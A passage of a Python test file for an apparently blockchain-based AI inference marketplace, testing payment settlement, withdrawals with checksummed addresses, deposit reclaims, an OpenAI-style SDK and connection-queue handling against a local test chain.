    assert alone.settle(item).settled_count == 1
    balance = alone.usdc.functions.balanceOf
    purse = market_module.Account.create().address
    listing = str(_id_of(alone, item.url))
    collect = ("collect", "--contract", alone.channel.address, "--to")
    withdraw = ("withdraw", listing, "--to")
    assert item.cli("exit", listing) == 0
    _later(alone, 7)
    mine = balance(item.account.address).call()
    for wrong in (purse.lower(), purse.upper().replace("0X", "0x"), purse[2:], purse[:-1]):
        for command in (collect, withdraw):
            assert item.cli(*command, wrong) == 1
            assert "not a checksummed address" in capsys.readouterr().err
    assert item.cli(*collect, purse) == 0
    assert balance(purse).call() == charge
    assert item.cli(*withdraw, purse) == 0
    assert balance(purse).call() == charge + 100_000_000
    assert balance(item.account.address).call() == mine


def test_buyer_uses_the_openai_interface(market: LocalMarket, honest: Provider, tmp_path: Path) -> None:
    from timp.sdk import OpenAI

    sdk = OpenAI(
        rpc_url=market.rpc_url, contract=market.channel.address, private_key=_new_key(market), confirmations=1,
        db_path=tmp_path / "sdk.db", market_address=market.contract.address, market_policy=str(market.policy_file),
    )  # fmt: skip
    answer = sdk.chat.completions.create(model=market.model, messages=ASK, max_tokens=16)
    assert "Simulated reply" in answer.choices[0].message.content


def test_provider_is_paid_after_a_restart(
    market: LocalMarket, tmp_path: Path, capsys: pytest.CaptureFixture[str], monkeypatch: pytest.MonkeyPatch
) -> None:
    """The keeper steps of spec/MARKET.md. A restart erases the disk, so drain comes before it."""
    from timp import keeper

    item = market.provider((330_000, 60_000, 1_330_000, 1_330_000))
    assert item.register() == 0
    monkeypatch.setenv("TIMP_KEEPER_PRIVATE_KEY", _new_key(market))
    config = tmp_path / "keeper.json"

    def settle(*options: str) -> dict[str, Any]:
        config.write_text(
            json.dumps(
                {
                    item.url: {
                        "outbox_token": "simulated-outbox-token",
                        "tls_spki_sha256": item.server.tls_pubkey_sha256.hex(),
                        "allowed_identities": [[item.account.address, item.service.signer.address]],
                    }
                }
            )
        )
        capsys.readouterr()
        code = keeper.main(
            ["--rpc-url", market.rpc_url, "--contract", market.channel.address, "--providers-config", str(config),
             "--tx-state-path", str(tmp_path / "tx.json"), "--confirmations", "1", "--once", *options]
        )  # fmt: skip
        out = capsys.readouterr().out
        assert code == 0, out
        return json.loads(out)

    drain = ("drain", item.url, "--policy", str(market.policy_file))
    client, charged = market.buyer(), 0
    for _ in range(2):
        charge = client.chat(market.model, ASK, max_tokens=16, provider_url=item.url).charge_micro_usdc
        charged += charge
        assert item.cli(*drain) == 1
        assert f"1 unsettled jobs worth {market_module._usdc(charge)}" in (out := capsys.readouterr().out)
        assert "Not safe to stop yet" in out
        assert settle("--min-batch-size", "8")["settled_count"] == 1, "a single run holds nothing back"
        market.w3.provider.make_request("evm_mine", [])  # Now the payment is confirmed,
        settle()  # and the next run tells the machine.
        assert item.cli(*drain, "--wait") == 0
        assert "safe to stop" in capsys.readouterr().out
        item.stop()
        item.start()
        assert item.service.journal.get_outbox() == []
        client.registry._entries.clear()
    before = market.usdc.functions.balanceOf(item.account.address).call()
    assert item.cli("collect", "--contract", market.channel.address) == 0
    assert f"moved {market_module._usdc(charged)}" in capsys.readouterr().out
    assert market.usdc.functions.balanceOf(item.account.address).call() == before + charged
    assert item.cli("collect", "--contract", market.channel.address) == 0
    assert "no settled earnings" in capsys.readouterr().out
    item.cli("exit", str(_id_of(market, item.url)))


def test_buyer_gets_an_unused_deposit_back_with_reclaim(alone: LocalMarket) -> None:
    item = alone.provider()
    assert item.register() == 0
    client = alone.buyer()
    usdc = alone.usdc.functions
    start = usdc.balanceOf(client.buyer_address).call()
    charge = client.chat(alone.model, ASK, max_tokens=16).charge_micro_usdc
    assert alone.settle(item).settled_count == 1
    assert usdc.balanceOf(client.buyer_address).call() < start - charge
    alone.w3.provider.make_request("evm_increaseTime", [7_300])
    alone.w3.provider.make_request("evm_mine", [])
    client.reclaim()
    assert usdc.balanceOf(client.buyer_address).call() == start - charge


def test_every_test_that_the_specification_names_exists() -> None:
    text = "".join((PROTOCOL / "spec" / name).read_text("utf-8") for name in ("MARKET.md", "STORIES.md"))
    files = [*(PROTOCOL / "tests").glob("test_*.py"), *(PROTOCOL / "contracts/test").glob("*.t.sol")]
    code = "".join(path.read_text("utf-8") for path in files)
    named = set(re.findall(r"`(test\w*_\w+)`", text))
    assert len(named) > 40 and not {name for name in named if f" {name}(" not in code}
    works = [line for line in text.splitlines() if re.search(r"\| Works\b", line)]
    assert len(works) > 30 and not [line for line in works if "`test" not in line]


def test_reused_port_keeps_its_place_in_the_queue(market: LocalMarket) -> None:
    """A client that reconnects from the same port must not make its new connection undroppable."""
    server = _small_provider(market).server
    ours, theirs = socket.socketpair()
    again, theirs_again = socket.socketpair()
    old, new = tuple(["10.0.0.1", 4000]), tuple(["10.0.0.1", 4000])
    with server._droppable_lock:
        server._droppable[id(old)] = ours
        server._droppable[id(new)] = again
    server.keep_connection(old)
    assert id(new) in server._droppable and server._drop_oldest()
    theirs.close()
    theirs_again.close()
